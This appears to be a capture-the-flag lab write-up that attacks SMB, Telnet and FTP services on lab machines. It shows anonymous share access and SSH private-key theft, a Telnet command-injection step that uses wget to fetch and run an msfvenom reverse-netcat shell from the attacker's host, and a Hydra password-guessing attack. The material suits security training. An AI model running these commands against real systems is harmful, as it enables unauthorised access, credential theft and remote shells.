# 🚩 WriteUp: Network Services

## Resolution:
**1. SMB Protocol:**

Target IP: 10.66.144.15

**Enumeration** 

We begin with an Nmap scan using -sV (Version detection) and -sC (Default scripts). This is crucial to identify not only if the port 445 is open, but if the service allows guest access or has known vulnerabilities

```bash
nmap -sV -sC 10.66.144.15
```
![alt text](scrennshoot/image.png)

To dig deeper into the SMB structure, we use enum4linux. It provides a massive dump of information, including OS details, Workgroup names, and user lists.

```bash
enum4linux -a 10.66.144.15
```
![alt text](<scrennshoot/image copy.png>)
![alt text](<scrennshoot/image copy 2.png>)
![alt text](<scrennshoot/image copy 3.png>)

Key discovery: The share /profiles shows an OK status, indicating it might be accessible without a password.

**Exploitation**

Using smbclient, we connect anonymously. Accessing shares this way often reveals sensitive files left by administrators.

```bash
smbclient //10.66.172.24/profiles -U Anonymous -p 445
get id_rsa
```

Inside, we found a message from the "Department Manager" to John Cactus. The note mentions SSH access, so we immediately looked for a .ssh directory. We found a private key (id_rsa) and downloaded it using the get command.

![alt text](<scrennshoot/image copy 10.png>)
![alt text](<scrennshoot/image copy 5.png>)
![alt text](<scrennshoot/image copy 4.png>)
![alt text](<scrennshoot/image copy 9.png>)
![alt text](<scrennshoot/image copy 6.png>)

Private keys require strict permissions to work. We used chmod 600 so the system trusts the key. Then, we logged in as cactus (a username identified earlier via enum4linux).

```bash
chmod 600 id_rsa
ssh -i id_rsa cactus@10.67.174.231
```

![alt text](<scrennshoot/image copy 11.png>)
![alt text](<scrennshoot/image copy 8.png>)
![alt text](<scrennshoot/image copy 7.png>)

**2. Telnet Protocol:**

Target IP: 10.64.159.149

**Enumeration**

A standard Nmap scan might show no open ports. This is because services sometimes run on non-standard ports to avoid detection. By scanning all 65,535 ports, we discovered Telnet running on port 8012.

```bash
nmap -sV -sC 10.64.159.149
nmap -sV -sC -p 1-65535 10.64.159.149
```

![alt text](<scrennshoot/image copy 13.png>)
![alt text](<scrennshoot/image copy 12.png>)

**Exploitation**

Telnet is an unencrypted, clear-text protocol. Upon connecting, we noticed standard commands didn't work. To verify if we had Command Injection or execution capabilities, we used tcpdump on our machine to listen for ICMP (ping) traffic while triggering a ping from the Telnet session.

```bash
telnet 10.64.159.149 8012
```

![alt text](<scrennshoot/image copy 14.png>)

```bash
tcpdump ip proto \\icmp -i tun0
.RUN ping 192.168.215.109 -c 1
```

Since we can execute commands via .RUN, we generated a reverse shell payload with msfvenom. We chose a reverse_netcat payload for its reliability in Unix environments.

```bash
msfvenom -p cmd/unix/reverse_netcat lhost=192.168.215.109 lport=4444 -f raw -o reverseNS.sh
cat reverseNS.sh
python -m http.server 80
```

![alt text](<scrennshoot/image copy 15.png>)
![alt text](<scrennshoot/image copy 16.png>)
![alt text](<scrennshoot/image copy 17.png>)

We hosted the file using a Python HTTP server (python -m http.server 80) so the victim machine could "download" our script using wget.

```bash
.RUN wget http://192.168.215.109/reverseNS.sh
.RUN bash reverseNS.sh
```
```bash
nc -lvnp 4444
```

Success: We received a connection back as root.

![alt text](<scrennshoot/image copy 18.png>)

**3. FTP Protocol:**

Target IP: 10.67.165.180

**Enumeration**

After a full port scan, we identified vsftpd running on port 21. Nmap's default scripts flagged that Anonymous login is allowed. This is a critical misconfiguration where a user can log in with Anonymous as the username and any password.

```bash
nmap -sV -sC -p 1-65535 10.67.165.180
```

![alt text](<scrennshoot/image copy 20.png>)

**Exploitation**

```bash
ftp 10.67.165.180
# Credentials:
# User: Anonymous
# Password: <vacio>
```

![alt text](<scrennshoot/image copy 19.png>)
![alt text](<scrennshoot/image copy 21.png>)

Inside the FTP, we found PUBLIC_NOTICE.txt. The message mentioned a user named Mike. Since we had a valid username but no password, we used Hydra to perform a dictionary attack using the rockyou.txt wordlist.

```bash
hydra -t 4 -l mike -P /usr/share/wordlists/rockyou.txt.gz -vV 10.67.165.180 ftp
```

![alt text](<scrennshoot/image copy 22.png>)

Note: We used -t 4 to limit parallel connections and avoid crashing the service or getting blocked.

With the cracked password (password), we logged back into the FTP service as mike and retrieved the final flag.

```bash
ftp 10.67.165.180
# Credentials:
# User: Mike
# Password: password
```

![alt text](<scrennshoot/image copy 23.png>)